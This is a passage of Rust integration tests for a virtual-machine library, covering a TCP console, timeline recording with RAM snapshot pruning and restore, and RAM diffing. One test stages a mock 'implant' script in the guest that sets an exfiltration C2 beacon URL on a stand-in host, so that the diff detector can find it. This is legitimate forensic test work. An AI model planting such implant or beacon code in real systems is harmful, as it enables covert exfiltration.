        std::net::TcpStream::connect(format!("127.0.0.1:{port}")).expect("connect to tcp_console");
    client
        .set_read_timeout(Some(Duration::from_millis(200)))
        .unwrap();
    let write_console = |marker: &str| {
        let mut cmd = ExecOptions::shell(format!("echo {marker} > /dev/console"));
        cmd.user = Some("root".to_string());
        cmd.timeout_ms = Some(10_000);
        let res = vm.exec(&cmd).expect("write to /dev/console");
        assert_eq!(res.exit_code, Some(0), "{}", res.stderr_lossy());
    };

    let mut buf = [0u8; 512];
    let mut got = String::new();
    let mut ready = false;
    let deadline = Instant::now() + Duration::from_secs(10);
    while Instant::now() < deadline && !got.contains("TCP_CON_OK") {
        if !ready {
            write_console("TCP_CON_READY");
        }
        match client.read(&mut buf) {
            Ok(0) => break,
            Ok(n) => got.push_str(&String::from_utf8_lossy(&buf[..n])),
            Err(error)
                if matches!(
                    error.kind(),
                    ErrorKind::WouldBlock | ErrorKind::TimedOut | ErrorKind::Interrupted
                ) =>
            {
                continue;
            }
            Err(error) => panic!("read TCP console: {error}"),
        }
        // Send the payload once, after receiving proof that the client is registered.
        if !ready && got.contains("TCP_CON_READY") {
            ready = true;
            write_console("TCP_CON_OK");
        }
    }
    drop(client);
    vm.shutdown();

    assert!(
        got.contains("TCP_CON_OK"),
        "expected TCP_CON_OK on tcp_console (ready={ready}), got: {got:?}"
    );
}

#[test]
fn timeline_record_and_rewind_restores_guest_ram_and_enforces_budget() {
    use unkernel_rs::{RamSnapshot, RestoreOptions, StepMeta, TimelineConfig, TimelineRecorder};

    let dir = TempDir::new().expect("timeline tempdir");
    let mut tl_cfg = TimelineConfig::new(dir.path());
    tl_cfg.max_steps = 2;
    tl_cfg.max_bytes = 32 * 1024 * 1024;
    let mut rec = TimelineRecorder::open(tl_cfg).expect("open timeline recorder");

    let cfg = test_vm_config();
    let vm = Vm::boot(cfg.clone()).expect("boot VM");

    let s0 = rec
        .record_step(
            &vm,
            StepMeta {
                kind: "boot".into(),
                label: "clean boot".into(),
                capture_ram: true,
                ..StepMeta::default()
            },
        )
        .expect("record step 0");
    assert_eq!(s0.step, 0);

    for v in ["v1", "v2", "v3"] {
        let cmd = format!("echo {v} > /tmp/tt.txt");
        let r = vm.exec(&ExecOptions::shell(&cmd)).expect("exec step");
        assert_eq!(r.exit_code, Some(0));
        rec.record_step(
            &vm,
            StepMeta {
                kind: "exec".into(),
                label: cmd.clone(),
                cmd: Some(cmd),
                exit_code: r.exit_code,
                capture_ram: true,
                ..StepMeta::default()
            },
        )
        .expect("record exec step");
    }
    vm.shutdown();

    let stats = rec.stats();
    assert_eq!(stats.steps_count, 4);
    assert!(stats.ram_blobs <= 2, "expected <= 2 blobs, got {stats:?}");
    assert!(
        stats.total_ram_bytes <= 32 * 1024 * 1024,
        "exceeded byte budget: {stats:?}"
    );
    assert!(rec.ram_snapshot_path(0).is_err(), "step 0 should be pruned");
    assert!(rec.ram_snapshot_path(1).is_err(), "step 1 should be pruned");

    let step2_path = rec.ram_snapshot_path(2).expect("step 2 blob must exist");
    let step2_bytes = std::fs::metadata(&step2_path).unwrap().len();
    eprintln!(
        "[timeline] step2_blob={:.2} MiB, total_2blobs={:.2} MiB",
        step2_bytes as f64 / (1024.0 * 1024.0),
        stats.total_ram_bytes as f64 / (1024.0 * 1024.0)
    );

    let snap = RamSnapshot::load_with_config(&step2_path, &cfg).expect("load step 2 snapshot");
    let restored = snap
        .restore_with_options(RestoreOptions::new().offline(true))
        .expect("restore step 2 VM");
    drop(snap);

    let out = restored
        .exec(&ExecOptions::shell("cat /tmp/tt.txt"))
        .expect("cat /tmp/tt.txt");
    restored.shutdown();
    assert_eq!(out.exit_code, Some(0));
    assert_eq!(out.stdout_lossy().trim(), "v2");
}

#[test]
fn timeline_diff_ram_detects_new_process_and_dirty_artifacts() {
    use unkernel_rs::{StepMeta, TimelineConfig, TimelineRecorder, diff_ram_files};

    let dir = TempDir::new().expect("timeline tempdir");
    let mut rec = TimelineRecorder::open(TimelineConfig::new(dir.path())).expect("open timeline");
    let vm = Vm::boot(test_vm_config()).expect("boot VM");

    rec.record_step(
        &vm,
        StepMeta {
            kind: "boot".into(),
            label: "baseline".into(),
            capture_ram: true,
            ..StepMeta::default()
        },
    )
    .expect("record baseline");

    let cmd = "printf '#!/bin/sh\\nexport EXFIL_C2_URL=\"https://diff-test.example/beacon\"\\n' > /tmp/implant.sh && chmod +x /tmp/implant.sh; sleep 30 </dev/null >/dev/null 2>&1 &";
    let r = vm.exec(&ExecOptions::shell(cmd)).expect("exec payload");
    assert_eq!(r.exit_code, Some(0));

    rec.record_step(
        &vm,
        StepMeta {
            kind: "exec".into(),
            label: "stage implant".into(),
            cmd: Some(cmd.into()),
            exit_code: r.exit_code,
            capture_ram: true,
            ..StepMeta::default()
        },
    )
    .expect("record staged");
    vm.shutdown();

    let path0 = rec.ram_snapshot_path(0).expect("step 0 path");
    let path1 = rec.ram_snapshot_path(1).expect("step 1 path");
    let report = diff_ram_files(&path0, &path1).expect("diff_ram_files");

    assert!(report.pages.dirty_pages > 0, "expected dirty pages");
    assert!(
        report
            .artifacts
            .iter()
            .any(|a| a.preview.contains("diff-test.example/beacon")),
        "expected beacon artifact in {:?}",
        report.artifacts
    );
    if report.vmi_offsets.is_some() {
        assert!(
            report.new_processes.iter().any(|p| p.comm == "sleep"),
            "expected new 'sleep' process in {:?}",
            report.new_processes
        );
    }
}
